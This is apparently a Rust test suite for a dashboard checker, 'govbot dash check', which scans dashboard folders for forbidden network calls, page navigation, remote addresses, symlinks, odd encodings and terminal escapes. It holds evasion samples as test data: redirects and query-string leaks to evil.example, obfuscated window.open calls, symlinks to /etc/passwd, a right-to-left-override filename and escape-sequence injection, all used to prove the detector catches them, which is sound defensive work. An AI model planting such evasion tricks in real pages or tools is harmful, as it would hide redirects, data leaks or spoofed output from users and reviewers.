//! `govbot dash check`: fixture dashboards (one clean, one with uncited numbers, one that uses
//! the network, one that names a catalog that does not exist) plus the manifest and SDK rules.
//! Each fixture holds only dashboard.json and index.html; the test adds the shipped govbot.js.

use govbot::dash_check::{check, registry_from_file, Level, Registry, Report, MANIFEST_SCHEMA, RULES, SHIPPED_SDK, SUPPORTED_KEYWORDS};
use std::fs;
use std::path::{Path, PathBuf};
use std::process::Command;

fn fixtures() -> PathBuf {
    Path::new(env!("CARGO_MANIFEST_DIR")).join("tests/fixtures/dashboards")
}

fn registry() -> Result<Registry, String> {
    registry_from_file(&fixtures().join("catalogs.json"))
}

/// Copy a fixture to a temp folder named like it, with the shipped govbot.js and govbot.css next to it.
fn stage(name: &str) -> (tempfile::TempDir, PathBuf) {
    let tmp = tempfile::tempdir().unwrap();
    let dest = tmp.path().join(name);
    fs::create_dir_all(&dest).unwrap();
    for f in ["dashboard.json", "index.html"] {
        fs::copy(fixtures().join(name).join(f), dest.join(f)).unwrap();
    }
    fs::write(dest.join("govbot.js"), SHIPPED_SDK).unwrap();
    fs::write(dest.join("govbot.css"), "body{}").unwrap();
    (tmp, dest)
}

fn run(name: &str) -> Report {
    let (_tmp, dest) = stage(name);
    check(&dest, &registry())
}

fn rules(r: &Report, level: Level) -> Vec<&'static str> {
    let mut v: Vec<_> = r.findings.iter().filter(|f| f.level == level).map(|f| f.rule).collect();
    v.dedup();
    v
}

fn has(r: &Report, rule: &str) -> bool {
    r.findings.iter().any(|f| f.rule == rule)
}

#[test]
fn a_clean_dashboard_passes_with_nothing_to_say() {
    let r = run("clean");
    assert!(r.ok, "{}", r.render());
    assert!(r.findings.is_empty(), "{}", r.render());
    assert_eq!(r.id.as_deref(), Some("clean"));
}

#[test]
fn the_starter_passes_too() {
    let starter = Path::new(env!("CARGO_MANIFEST_DIR")).join("../../apps/desktop/dashboards/starter");
    let r = check(&starter, &registry());
    assert!(r.findings.is_empty(), "{}", r.render());
    // govbot.js is held by the check; keep the stylesheet copy from drifting too
    let sdk = Path::new(env!("CARGO_MANIFEST_DIR")).join("../../apps/desktop/dashboards/sdk");
    assert_eq!(fs::read(starter.join("govbot.css")).unwrap(), fs::read(sdk.join("govbot.css")).unwrap());
}

#[test]
fn every_dashboard_in_the_repo_registry_passes() {
    // dashboards/<id>/ are what the Desktop + tab offers to download (dashboards/registry.json),
    // so each one must pass against the real catalog registry.
    let root = Path::new(env!("CARGO_MANIFEST_DIR")).join("../..");
    let real = registry_from_file(&root.join("catalogs/data.json"));
    let mut seen = 0;
    for e in fs::read_dir(root.join("dashboards")).unwrap().flatten() {
        if !e.path().is_dir() || e.file_name().to_string_lossy().starts_with('.') {
            continue;
        }
        let r = check(&e.path(), &real);
        assert!(r.findings.is_empty(), "{}: {}", e.path().display(), r.render());
        seen += 1;
    }
    assert!(seen >= 1, "dashboards/ holds at least the example dashboard");
}

#[test]
fn uncited_numbers_are_errors_with_their_line() {
    let r = run("uncited");
    assert!(!r.ok);
    let lines: Vec<_> = r.findings.iter().filter(|f| f.rule == "uncited-number").map(|f| (f.file.clone().unwrap_or_default(), f.line)).collect();
    // <b>41</b>, <span>41</span>, textContent = r.rows.length, and no govbot.show at all
    assert!(lines.contains(&("index.html".into(), Some(6))), "{lines:?}");
    assert!(lines.contains(&("index.html".into(), Some(7))), "{lines:?}");
    assert!(lines.contains(&("index.html".into(), Some(12))), "{lines:?}");
    assert!(lines.iter().any(|(f, l)| f.is_empty() && l.is_none()), "{lines:?}");
}

#[test]
fn network_use_and_hand_written_messages_are_errors() {
    let r = run("uses-fetch");
    assert!(!r.ok);
    let e = rules(&r, Level::Error);
    for want in ["uses-fetch", "uses-network", "remote-url", "raw-bridge"] {
        assert!(e.contains(&want), "{want} missing from {e:?}\n{}", r.render());
    }
    assert!(r.findings.iter().any(|f| f.rule == "remote-url" && f.message.contains("cdn.example.org")));
}

#[test]
fn a_catalog_that_is_not_in_the_registry_is_an_error_that_names_the_known_ones() {
    let r = run("bad-catalog");
    assert!(!r.ok);
    let f = r.findings.iter().find(|f| f.rule == "unknown-catalog").unwrap_or_else(|| panic!("{}", r.render()));
    assert!(f.message.contains("no-such-catalog") && f.message.contains("legislation-il"), "{}", f.message);
    // and querying one the manifest never declared is caught from the page
    assert!(r.findings.iter().any(|f| f.rule == "undeclared-catalog" && f.message.contains("other-undeclared")), "{}", r.render());
}

#[test]
fn a_missing_registry_is_an_error_not_a_pass() {
    let (_tmp, dest) = stage("clean");
    let r = check(&dest, &registry_from_file(Path::new("/nonexistent/data.json")));
    assert!(!r.ok);
    assert!(has(&r, "no-registry"));
}

#[test]
fn the_svg_namespace_is_not_a_remote_address() {
    let r = run("clean");
    assert!(!has(&r, "remote-url"), "{}", r.render());
}

fn edit(name: &str, file: &str, f: impl Fn(String) -> String) -> (tempfile::TempDir, PathBuf) {
    let (tmp, dest) = stage(name);
    let p = dest.join(file);
    fs::write(&p, f(fs::read_to_string(&p).unwrap())).unwrap();
    (tmp, dest)
}

#[test]
fn manifest_rules() {
    let bad = |from: &str, to: &str| {
        let (_t, d) = edit("clean", "dashboard.json", |s| s.replace(from, to));
        check(&d, &registry())
    };
    assert!(has(&bad("\"id\": \"clean\"", "\"id\": \"other\""), "manifest-invalid"), "id must equal the folder name");
    assert!(has(&bad("\"id\": \"clean\"", "\"id\": \"for-you\""), "manifest-invalid"), "reserved id");
    assert!(has(&bad("\"id\": \"clean\"", "\"id\": \"Clean_1\""), "manifest-invalid"), "id pattern");
    assert!(has(&bad("\"entry\": \"index.html\"", "\"entry\": \"../index.html\""), "manifest-invalid"));
    assert!(has(&bad("\"entry\": \"index.html\"", "\"entry\": \"a\\\\b.html\""), "manifest-invalid"));
    assert!(has(&bad("\"entry\": \"index.html\"", "\"entry\": \"/etc/passwd\""), "manifest-invalid"));
    assert!(has(&bad("\"entry\": \"index.html\"", "\"entry\": \"nope.html\""), "entry-missing"));
    assert!(has(&bad("\"bridge\": 1", "\"bridge\": 2"), "manifest-invalid"));
    assert!(has(&bad("\"listens\": [\"issues\"]", "\"listens\": [\"address\"]"), "manifest-invalid"));
    assert!(has(&bad("\"version\": \"0.1.0\"", "\"version\": \"1\""), "manifest-invalid"));
    assert!(has(&bad("\"bridge\": 1,", "\"bridge\": 1, \"homepage\": \"x\","), "manifest-invalid"), "unknown field");
    assert!(has(&bad("\"required\": false", "\"required\": \"no\""), "manifest-invalid"));
    assert!(has(&bad("{ \"id\": \"fec-donors\", \"required\": false }", "{ \"id\": \"legislation-il\", \"required\": false }"), "manifest-invalid"), "listed twice");
    let (_t, d) = edit("clean", "dashboard.json", |_| "{ not json".into());
    assert!(has(&check(&d, &registry()), "manifest-invalid"));
    let (_t, d) = stage("clean");
    fs::remove_file(d.join("dashboard.json")).unwrap();
    assert!(has(&check(&d, &registry()), "manifest-missing"));
}

#[test]
fn govbot_js_must_be_the_shipped_one() {
    let (_t, d) = edit("clean", "govbot.js", |s| s.replace("var BRIDGE = 1;", "var BRIDGE = 1; /* mine */"));
    assert!(has(&check(&d, &registry()), "sdk-changed"));
    let (_t, d) = stage("clean");
    fs::remove_file(d.join("govbot.js")).unwrap();
    assert!(has(&check(&d, &registry()), "sdk-missing"));
    // Windows line endings are the same file
    let (_t, d) = edit("clean", "govbot.js", |s| s.replace('\n', "\r\n"));
    assert!(check(&d, &registry()).ok);
    // not loading it is as bad as not having it
    let (_t, d) = edit("clean", "index.html", |s| s.replace("<script src=\"govbot.js\"></script>", ""));
    assert!(has(&check(&d, &registry()), "sdk-not-loaded"));
}

#[test]
fn a_page_in_a_subfolder_loads_the_sdk_from_the_root() {
    let (_t, d) = stage("clean");
    fs::create_dir(d.join("pages")).unwrap();
    let html = fs::read_to_string(d.join("index.html")).unwrap().replace("href=\"govbot.css\"", "href=\"../govbot.css\"").replace("src=\"govbot.js\"", "src=\"../govbot.js\"");
    fs::write(d.join("pages/home.html"), html).unwrap();
    fs::remove_file(d.join("index.html")).unwrap();
    let m = fs::read_to_string(d.join("dashboard.json")).unwrap().replace("index.html", "pages/home.html");
    fs::write(d.join("dashboard.json"), m).unwrap();
    let r = check(&d, &registry());
    assert!(r.ok && r.findings.is_empty(), "{}", r.render());
}

#[test]
fn warnings_do_not_fail_a_dashboard() {
    let (_t, d) = edit("clean", "index.html", |s| s.replace("<h1>Housing bills</h1>", "").replace("link rel=\"stylesheet\" href=\"govbot.css\"", "meta name=\"x\"").replace("Bills with housing", "The 12 bills with housing"));
    let r = check(&d, &registry());
    assert!(r.ok, "{}", r.render());
    let w = rules(&r, Level::Warning);
    for want in ["no-heading", "css-not-loaded", "number-in-text"] {
        assert!(w.contains(&want), "{want} missing from {w:?}");
    }
}

#[test]
fn settings_without_listens_is_a_warning() {
    let (_t, d) = edit("clean", "dashboard.json", |s| s.replace(",\n  \"listens\": [\"issues\"]", ""));
    let r = check(&d, &registry());
    assert!(r.ok && has(&r, "settings-not-listened"), "{}", r.render());
}

#[cfg(unix)]
#[test]
fn a_link_in_the_folder_is_an_error() {
    let (_t, d) = stage("clean");
    std::os::unix::fs::symlink("/etc/passwd", d.join("data.txt")).unwrap();
    assert!(has(&check(&d, &registry()), "symlink"));
}

// ----- the command itself: exit code and --json -----

fn govbot(args: &[&str]) -> std::process::Output {
    Command::new(env!("CARGO_BIN_EXE_govbot")).args(args).output().unwrap()
}

#[test]
fn the_command_exits_0_for_clean_and_1_for_errors_and_2_for_no_folder() {
    let cat = fixtures().join("catalogs.json");
    let cat = cat.to_str().unwrap();
    let (_t, clean) = stage("clean");
    let o = govbot(&["dash", "check", clean.to_str().unwrap(), "--catalogs", cat]);
    assert_eq!(o.status.code(), Some(0), "{}", String::from_utf8_lossy(&o.stdout));
    assert!(String::from_utf8_lossy(&o.stdout).contains("clean: passes"));

    let (_t, bad) = stage("uses-fetch");
    let o = govbot(&["dash", "check", bad.to_str().unwrap(), "--catalogs", cat]);
    assert_eq!(o.status.code(), Some(1));
    let out = String::from_utf8_lossy(&o.stdout);
    assert!(out.contains("error") && out.contains("index.html:9") && out.contains("[uses-fetch]"), "{out}");

    let o = govbot(&["dash", "check", "/nonexistent/folder", "--catalogs", cat]);
    assert_eq!(o.status.code(), Some(2));
}

#[test]
fn json_output_has_the_findings_and_the_same_exit_code() {
    let cat = fixtures().join("catalogs.json");
    let (_t, d) = stage("bad-catalog");
    let o = govbot(&["dash", "check", d.to_str().unwrap(), "--catalogs", cat.to_str().unwrap(), "--json"]);
    assert_eq!(o.status.code(), Some(1));
    let v: serde_json::Value = serde_json::from_slice(&o.stdout).unwrap();
    assert_eq!(v["ok"], false);
    assert_eq!(v["id"], "bad-catalog");
    assert!(v["errors"].as_u64().unwrap() >= 2);
    assert!(v["findings"].as_array().unwrap().iter().any(|f| f["rule"] == "unknown-catalog" && f["level"] == "error" && f["file"] == "dashboard.json"));
}

#[test]
fn the_schema_is_the_one_statement_of_the_manifest_rules() {
    let bad = |from: &str, to: &str| {
        let (_t, d) = edit("clean", "dashboard.json", |s| s.replace(from, to));
        let r = check(&d, &registry());
        r.findings.iter().filter(|f| f.rule == "manifest-invalid").map(|f| f.message.clone()).collect::<Vec<_>>()
    };
    // blank text is refused everywhere the schema says so (it used to pass the schema and fail the checker)
    assert!(!bad("\"name\": \"Clean\"", "\"name\": \"  \"").is_empty());
    assert!(!bad("\"author\": \"Test\"", "\"author\": \"\"").is_empty());
    assert!(!bad("\"description\": \"A passing dashboard: one sourced number.\"", "\"description\": \"\\t\"").is_empty());
    assert!(!bad("\"icon\": \"home\"", "\"icon\": \"Home Icon\"").is_empty());
    // the schema's own plain sentence reaches the author
    assert!(bad("\"bridge\": 1", "\"bridge\": 3")[0].contains("bridge must be 1"), "x-message is used");
    assert!(bad("\"id\": \"clean\"", "\"id\": \"explore\"").iter().any(|m| m.contains("not for-you or explore")));
    assert!(bad("[\"issues\"]", "[\"issues\", \"issues\"]").iter().any(|m| m.contains("each once")));
    // the name is what the tab bar takes: 40 characters at most, never a built-in tab's
    assert!(bad("\"name\": \"Clean\"", &format!("\"name\": \"{}\"", "x".repeat(40))).is_empty());
    assert!(bad("\"name\": \"Clean\"", &format!("\"name\": \"{}\"", "x".repeat(41))).iter().any(|m| m.contains("1 to 40 characters")));
    for taken in ["Settings", "for you", " Explore ", "+", "ADD"] {
        assert!(bad("\"name\": \"Clean\"", &format!("\"name\": \"{taken}\"")).iter().any(|m| m.contains("built-in tab")), "{taken:?}");
    }
    assert!(bad("\"name\": \"Clean\"", "\"name\": \"Settings and more\"").is_empty());
    // a nested problem says where it is
    assert!(bad("\"required\": true", "\"required\": 1").iter().any(|m| m.starts_with("catalogs[0]")));
    // and a manifest that follows the schema has no problems
    assert!(bad("\"name\": \"Clean\"", "\"name\": \"Clean\"").is_empty());
}

#[test]
fn the_checker_understands_every_keyword_the_schema_uses() {
    fn walk(schema: &serde_json::Value, found: &mut Vec<String>) {
        let Some(obj) = schema.as_object() else { return };
        for (k, v) in obj {
            found.push(k.clone());
            match k.as_str() {
                "properties" => v.as_object().unwrap().values().for_each(|s| walk(s, found)),
                "items" | "not" => walk(v, found),
                _ => {}
            }
        }
    }
    let schema: serde_json::Value = serde_json::from_str(MANIFEST_SCHEMA).unwrap();
    let mut found = Vec::new();
    walk(&schema, &mut found);
    // "properties" holds property names, not keywords; walk only descended into their schemas
    let unknown: Vec<&String> = found.iter().filter(|k| !SUPPORTED_KEYWORDS.contains(&k.as_str())).collect();
    assert!(unknown.is_empty(), "the schema uses {unknown:?}, which govbot dash check does not evaluate: add it to validate() or drop it");
    // the checked-in file is the one the binary embeds
    assert_eq!(fs::read_to_string(Path::new(env!("CARGO_MANIFEST_DIR")).join("../../schemas/govbot.dashboard.schema.json")).unwrap(), MANIFEST_SCHEMA);
}

#[test]
fn the_json_shape_matches_its_schema_and_every_rule_is_listed() {
    let schema: serde_json::Value = serde_json::from_str(&fs::read_to_string(Path::new(env!("CARGO_MANIFEST_DIR")).join("../../schemas/govbot.dash.check.schema.json")).unwrap()).unwrap();
    let listed: Vec<&str> = schema["properties"]["findings"]["items"]["properties"]["rule"]["enum"].as_array().unwrap().iter().map(|v| v.as_str().unwrap()).collect();
    let mut a: Vec<&str> = listed.clone();
    let mut b: Vec<&str> = RULES.to_vec();
    a.sort();
    b.sort();
    assert_eq!(a, b, "schemas/govbot.dash.check.schema.json and RULES must list the same rules");

    let r = run("uses-fetch");
    let v = serde_json::to_value(&r).unwrap();
    let mut keys: Vec<&str> = v.as_object().unwrap().keys().map(String::as_str).collect();
    keys.sort();
    let mut want: Vec<&str> = schema["required"].as_array().unwrap().iter().map(|v| v.as_str().unwrap()).collect();
    want.sort();
    assert_eq!(keys, want);
    let allowed: Vec<&str> = schema["properties"]["findings"]["items"]["properties"].as_object().unwrap().keys().map(String::as_str).collect();
    for f in v["findings"].as_array().unwrap() {
        assert!(f.as_object().unwrap().keys().all(|k| allowed.contains(&k.as_str())), "{f}");
        assert!(f["level"] == "error" || f["level"] == "warning");
        assert!(listed.contains(&f["rule"].as_str().unwrap()), "{f}");
    }
}

// ----- the scans cannot be hidden from -----

fn with_script(body: &str) -> Report {
    let (_t, d) = edit("clean", "index.html", |s| s.replace("// The bridge does the asking and the showing.", body));
    check(&d, &registry())
}

#[test]
fn a_banned_name_counts_in_a_comment_a_string_or_after_a_fake_comment() {
    assert!(has(&with_script("// fetch(url) would be wrong here"), "uses-fetch"));
    assert!(has(&with_script("var a = \"/*\"; fetch(u); var b = \"*/\";"), "uses-fetch"));
    assert!(has(&with_script("/* old */ new WebSocket(u)"), "uses-network"));
}

#[test]
fn one_invalid_byte_does_not_hide_a_file() {
    let (_t, d) = stage("clean");
    let mut bytes = fs::read(d.join("index.html")).unwrap();
    let at = bytes.windows(8).position(|w| w == b"<script>").unwrap() + 8;
    bytes.splice(at..at, b"// \xFF\xFE\nfetch(\"x\");\n".iter().copied());
    fs::write(d.join("index.html"), bytes).unwrap();
    let r = check(&d, &registry());
    assert!(has(&r, "uses-fetch") && !r.ok, "{}", r.render());
}

#[test]
fn a_utf16_script_is_read_as_a_browser_would() {
    let (_t, d) = stage("clean");
    let mut bytes = vec![0xFF, 0xFE];
    for u in "fetch('x')".encode_utf16() {
        bytes.extend_from_slice(&u.to_le_bytes());
    }
    fs::write(d.join("extra.js"), bytes).unwrap();
    assert!(has(&check(&d, &registry()), "uses-fetch"));
}

#[test]
fn a_script_with_any_extension_is_scanned() {
    let (_t, d) = edit("clean", "index.html", |s| s.replace("<script src=\"govbot.js\"></script>", "<script src=\"govbot.js\"></script><script src=\"app.txt\"></script><script src=\"logo.png\"></script>"));
    fs::write(d.join("app.txt"), "fetch('x')").unwrap();
    fs::write(d.join("logo.png"), "new WebSocket('x')").unwrap();
    let r = check(&d, &registry());
    assert!(r.findings.iter().any(|f| f.rule == "uses-fetch" && f.file.as_deref() == Some("app.txt")), "{}", r.render());
    assert!(r.findings.iter().any(|f| f.rule == "uses-network" && f.file.as_deref() == Some("logo.png")), "{}", r.render());
}

#[test]
fn a_real_picture_is_not_read_as_text() {
    let (_t, d) = stage("clean");
    fs::write(d.join("mark.png"), b"\x89PNG\r\n\x1a\n<x:xmpmeta xmlns:x=\"http://ns.adobe.com/x/\">http://ns.adobe.com/xap/1.0/").unwrap();
    assert!(check(&d, &registry()).findings.is_empty());
}

#[test]
fn navigation_webrtc_and_refresh_are_errors() {
    for (code, what) in [
        ("window.open('x')", "window.open"),
        ("location.href = 'x'", "location.href"),
        ("window.location = 'x'", "window.location"),
        ("document.location.replace('x')", "document.location"),
        ("location.assign('x')", "location.assign"),
        ("top.location = 'x'", "top.location"),
        ("parent.document.title", "parent.document"),
        ("new RTCPeerConnection({})", "WebRTC"),
        ("new webkitRTCPeerConnection({})", "webkit WebRTC"),
    ] {
        let r = with_script(code);
        assert!(has(&r, "navigates") || has(&r, "uses-webrtc"), "{what} was not flagged:\n{}", r.render());
    }
    let (_t, d) = edit("clean", "index.html", |s| s.replace("<title>", "<meta http-equiv=\"refresh\" content=\"0;url=x.html\"><title>"));
    assert!(has(&check(&d, &registry()), "navigates"));
}

#[test]
fn a_variable_called_location_and_the_word_in_settings_are_fine() {
    let r = with_script("const location = 1; let where = settings.location; if (where.location === 1) {} document.title = 'a location';");
    assert!(!has(&r, "navigates"), "{}", r.render());
    // the natural code of a dashboard that listens to the person's location
    let r = with_script("(function () { var location; govbot.settings().then(function (s) { location = s.location; }); })();");
    assert!(!has(&r, "navigates"), "{}", r.render());
    let r = with_script("function show(location) { return location; } var f = (location) => location;");
    assert!(!has(&r, "navigates"), "{}", r.render());
}

#[test]
fn ordinary_words_and_attributes_are_not_navigation() {
    let (_t, d) = edit("clean", "index.html", |s| {
        s.replace("<title>Clean</title>", "<title>Clean</title><meta name=\"description\" content=\"Refresh weekly\">")
            .replace("<span id=\"n\">", "<p data-location=\"district\">Bills still open (in committee), location = Chicago</p><span id=\"n\">")
    });
    let r = check(&d, &registry());
    assert!(!has(&r, "navigates"), "{}", r.render());
}

#[test]
fn a_top_level_var_location_still_navigates() {
    // at the top of a classic script `var location` is the page's own location: the initializer navigates
    for code in ["var location = 'x';", "var location = \"https:\" + \"//evil.example/?d=1\";", "location = 'x';"] {
        assert!(has(&with_script(code), "navigates") || has(&with_script(code), "remote-url"), "{code}");
    }
}

#[test]
fn more_navigation_forms_are_caught_and_the_check_says_it_is_literal_forms() {
    for code in [
        "navigation.navigate('x')",
        "var m = document.createElement('meta'); m.httpEquiv = 'refresh';",
        "location['href'] = 'x'",
        "location.host = 'x'",
        "location.pathname = '/x'",
        "var u = '\\u0077indow.open'; window\\u002eopen('x')",
    ] {
        let r = with_script(code);
        assert!(has(&r, "navigates"), "{code} was not flagged:\n{}", r.render());
    }
    // entity-encoded markup and an address split in two
    let (_t, d) = edit("clean", "index.html", |s| s.replace("<title>", "<meta http-equiv=\"&#114;efresh\" content=\"0\"><title>"));
    assert!(has(&check(&d, &registry()), "navigates"));
    let (_t, d) = edit("clean", "index.html", |s| s.replace("<title>", "<link rel=\"stylesheet\" href=\"&#104;ttps://evil.example/x.css\"><title>"));
    assert!(has(&check(&d, &registry()), "remote-url"));
    assert!(has(&with_script("var u = 'https:' + '//evil.example';"), "remote-url"));
    let (_t, d) = edit("clean", "index.html", |s| s.replace("<title>", "<script>\nfetch('x')"));
    assert!(has(&check(&d, &registry()), "uses-fetch"), "an unclosed script is still read");
    let (_t, d) = edit("clean", "index.html", |s| s.replace("<span id=\"n\">", "<a href=\"javascript:location='x'\" onclick=\"open('x')\">go</a><span id=\"n\">"));
    assert!(has(&check(&d, &registry()), "navigates"));
}

#[test]
fn encodings_other_than_utf8_and_control_bytes_are_errors() {
    let (_t, d) = edit("clean", "index.html", |s| s.replace("<meta charset=\"utf-8\">", "<meta charset=\"iso-2022-jp\">"));
    assert!(has(&check(&d, &registry()), "bad-encoding"));
    let (_t, d) = edit("clean", "index.html", |s| s.replace("<script src=\"govbot.js\">", "<script src=\"govbot.js\" charset=\"utf-16le\">"));
    assert!(has(&check(&d, &registry()), "bad-encoding"));
    let (_t, d) = stage("clean");
    fs::write(d.join("app.js"), "var a = 1;\u{1b}[8m").unwrap();
    assert!(has(&check(&d, &registry()), "bad-encoding"));
    fs::write(d.join("app.js"), "var a = 1;\0").unwrap();
    assert!(has(&check(&d, &registry()), "bad-encoding"));
    fs::write(d.join("app.js"), "@charset \"windows-1252\";").unwrap();
    assert!(has(&check(&d, &registry()), "bad-encoding"));
    fs::write(d.join("app.js"), "var a = 1;").unwrap();
    assert!(!has(&check(&d, &registry()), "bad-encoding"));
}

#[test]
fn a_favicon_or_a_preloaded_font_is_not_read_as_code_but_a_stylesheet_is() {
    let (_t, d) = edit("clean", "index.html", |s| s.replace("<title>", "<link rel=\"icon\" href=\"icon.png\"><link rel=\"preload\" as=\"font\" href=\"f.woff2\"><title>"));
    fs::write(d.join("icon.png"), b"\x89PNG http://ns.adobe.com/xap/1.0/").unwrap();
    fs::write(d.join("f.woff2"), b"wOF2 https://licence.example/ ").unwrap();
    let r = check(&d, &registry());
    assert!(r.findings.is_empty(), "{}", r.render());
    // a script or stylesheet named with bare (unquoted) values is read, whatever its extension
    fs::write(d.join("x.png"), b"fetch('x')").unwrap();
    let (_t2, d2) = edit("clean", "index.html", |s| s.replace("<title>", "<script src=x.png></script><title>"));
    fs::write(d2.join("x.png"), b"fetch('x')").unwrap();
    assert!(has(&check(&d2, &registry()), "uses-fetch"));
    // govbot.js named without quotes is still loaded
    let (_t3, d3) = edit("clean", "index.html", |s| s.replace("<script src=\"govbot.js\">", "<script src=govbot.js>"));
    assert!(!has(&check(&d3, &registry()), "sdk-not-loaded"));
}

#[test]
fn notes_and_guides_in_the_folder_are_not_code() {
    // The guides a "Build with Claude" folder may carry name XMLHttpRequest, WebSocket, postMessage...
    let (_t, d) = stage("clean");
    for f in ["GOVBOT_WAY.md", "DASHBOARDS.md", "REQUEST.md", "notes.txt"] {
        fs::write(d.join(f), "Never use fetch( or XMLHttpRequest or WebSocket or window.parent.postMessage. See https://example.org/ and window.open.").unwrap();
    }
    let r = check(&d, &registry());
    assert!(r.findings.is_empty(), "{}", r.render());
    // but a page that names one as its script still has it read
    let (_t2, d2) = edit("clean", "index.html", |s| s.replace("<title>", "<script src=\"notes.txt\"></script><title>"));
    fs::write(d2.join("notes.txt"), "fetch('x')").unwrap();
    assert!(has(&check(&d2, &registry()), "uses-fetch"));
}

#[cfg(unix)]
#[test]
fn a_pipe_or_a_device_named_by_a_page_is_never_opened() {
    let (_t, d) = edit("clean", "index.html", |s| s.replace("<title>", "<script src=\"x.png\"></script><link rel=\"stylesheet\" href=\"y.woff\"><title>"));
    assert!(Command::new("mkfifo").arg(d.join("x.png")).status().unwrap().success());
    std::os::unix::fs::symlink("/dev/zero", d.join("y.woff")).unwrap();
    // A hang here is the failure: run it on a thread and give it a few seconds.
    let (tx, rx) = std::sync::mpsc::channel();
    std::thread::spawn(move || tx.send(check(&d, &registry())).ok());
    let r = rx.recv_timeout(std::time::Duration::from_secs(10)).expect("dash check hung on a pipe or a device");
    assert!(has(&r, "special-file") && has(&r, "symlink"), "{}", r.render());
}

#[test]
fn bad_type_is_found_wherever_type_sits_in_the_options() {
    let r = with_script("govbot.query('legislation-il', { limit: 5, type: 'nope' }).then(function (q) { govbot.show(document.getElementById('n'), q.rows.length, q.rows); });");
    assert!(has(&r, "bad-type"), "{}", r.render());
    // a `type` nested in the filter is a filter field, not the record type
    let r = with_script("govbot.query('legislation-il', { type: 'bills', filter: { type: { equals: 'nope' } } }).then(function (q) { govbot.show(document.getElementById('n'), q.rows.length, q.rows); });");
    assert!(!has(&r, "bad-type"), "{}", r.render());
}

#[test]
fn files_that_cannot_be_checked_are_errors_not_passes() {
    let (_t, d) = stage("clean");
    fs::write(d.join("big.js"), vec![b' '; 3 * 1024 * 1024]).unwrap();
    assert!(has(&check(&d, &registry()), "too-big"));
    #[cfg(unix)]
    {
        let (_t, d) = stage("clean");
        assert!(Command::new("mkfifo").arg(d.join("pipe.js")).status().unwrap().success());
        assert!(has(&check(&d, &registry()), "special-file"));
    }
}

#[test]
fn entry_may_be_written_with_a_dot_and_entities_are_not_numbers() {
    let (_t, d) = edit("clean", "dashboard.json", |s| s.replace("\"entry\": \"index.html\"", "\"entry\": \"./index.html\""));
    assert!(check(&d, &registry()).ok);
    let (_t, d) = edit("clean", "index.html", |s| s.replace("Bills with housing", "Bills that don&#8217;t hide, with housing"));
    assert!(!has(&check(&d, &registry()), "number-in-text"));
}

#[test]
fn queries_are_checked_against_the_registry_types_and_dynamic_ones_are_flagged() {
    let r = with_script("govbot.query(\"legislation-il\", { type: \"vibes\" });");
    assert!(r.findings.iter().any(|f| f.rule == "bad-type" && f.message.contains("bills, votes")), "{}", r.render());
    let r = with_script("var c = 'legislation-il'; govbot.query(c, { type: 'bills' });");
    assert!(has(&r, "dynamic-catalog") && r.ok, "{}", r.render());
    let r = with_script("govbot.query('legislation-il', { type: 'votes' });");
    assert!(!has(&r, "bad-type"));
}

#[test]
fn text_from_the_dashboard_cannot_carry_terminal_escapes_into_the_report() {
    let (_t, d) = edit("clean", "index.html", |s| s.replace("<h1>Housing bills</h1>", "<h1>x</h1><span>\u{1b}[2K\u{1b}[1Apasses</span><b>7</b>"));
    let r = check(&d, &registry());
    let out = r.render();
    assert!(!out.contains('\u{1b}'), "{out:?}");
    // a right-to-left override in a file name must not reorder the line a person reads
    let (_t, d) = stage("clean");
    fs::write(d.join("a\u{202e}gnp.js"), "fetch('x')").unwrap();
    let out = check(&d, &registry()).render();
    assert!(!out.contains('\u{202e}') && out.contains("202e"), "{out:?}");
    // --json is safe as JSON escapes them
    assert!(serde_json::to_string(&r).unwrap().is_ascii());
}

#[test]
fn the_default_registry_is_the_one_built_into_govbot() {
    let (_t, d) = stage("clean");
    let o = govbot(&["dash", "check", d.to_str().unwrap(), "--json"]);
    let v: serde_json::Value = serde_json::from_slice(&o.stdout).unwrap();
    let in_repo = Path::new(env!("CARGO_MANIFEST_DIR")).join("../../catalogs/data.json").exists();
    if in_repo {
        // no --catalogs and a different folder: the repo's registry knows the catalogs the clean fixture names
        assert_eq!(o.status.code(), Some(0), "{v}");
    } else {
        // this checkout has no catalogs/data.json yet: the build says so, never "passes"
        assert_eq!(o.status.code(), Some(1));
        assert!(v["findings"].as_array().unwrap().iter().any(|f| f["rule"] == "no-registry" && f["message"].as_str().unwrap().contains("built without catalogs/data.json")), "{v}");
    }
}

#[test]
fn json_is_printed_for_a_missing_folder_too() {
    let o = govbot(&["dash", "check", "/nonexistent/folder", "--json"]);
    assert_eq!(o.status.code(), Some(2));
    let v: serde_json::Value = serde_json::from_slice(&o.stdout).unwrap();
    assert_eq!(v["ok"], false);
    assert_eq!(v["findings"][0]["rule"], "not-a-folder");
}

// ---------- round 4: the second review of dash/sdk ----------

fn page_with(html_edit: impl Fn(String) -> String) -> Report {
    let (_t, d) = edit("clean", "index.html", html_edit);
    check(&d, &registry())
}

#[test]
fn meta_refresh_is_found_in_any_case_and_when_script_sets_it() {
    assert!(has(&page_with(|s| s.replace("<title>", "<meta http-equiv=\"Refresh\" content=\"0;url=//evil.example/\"><title>")), "navigates"));
    assert!(has(&with_script("document.head.appendChild(Object.assign(document.createElement('meta'), {})).setAttribute('http-equiv', 'refresh');"), "navigates"));
    // a protocol-relative address in a content="...;url=//host" is a remote address
    assert!(has(&page_with(|s| s.replace("<title>", "<meta name=\"x\" content=\"0;url=//evil.example/\"><title>")), "remote-url"));
}

#[test]
fn var_is_exempt_only_inside_a_function() {
    // `var` inside a block is still the page's location
    for code in ["try { var location = '//evil.example/?d=1'; } catch (e) {}", "if (true) { var location = 'x'; }", "{ var location = 'x'; }"] {
        assert!(has(&with_script(code), "navigates"), "{code}");
    }
    // in a function, in a nested function, as a parameter, in an arrow: the author's own
    for code in [
        "function f() { var location = 1; if (location) { location = 2; } }",
        "(function () { var location; (function () { location = 1; })(); })();",
        "var g = function (location) { location = 3; };",
        "var h = (location) => { location = 4; };",
        "class A { m(location) { location = 5; } }",
        "let location = 6; location = 7;",
    ] {
        let r = with_script(code);
        assert!(!has(&r, "navigates"), "{code}\n{}", r.render());
    }
    // braces and the word inside strings and regular expressions do not confuse the scope
    assert!(has(&with_script("var s = '}}}}'; var r = /'/; location = 'x'; var q = \"'\";"), "navigates"));
    assert!(!has(&with_script("var s = 'location = 1'; // location = 2\n/* location = 3 */ var re = /location = 4/;"), "navigates"));
}

#[test]
fn javascript_addresses_and_script_tags_are_read_the_way_a_browser_reads_them() {
    // the whole attribute value, not up to the first quote
    assert!(has(&page_with(|s| s.replace("<span id=\"n\">", "<a href=\"javascript:location='//evil.example/'\">go</a><span id=\"n\">")), "navigates"));
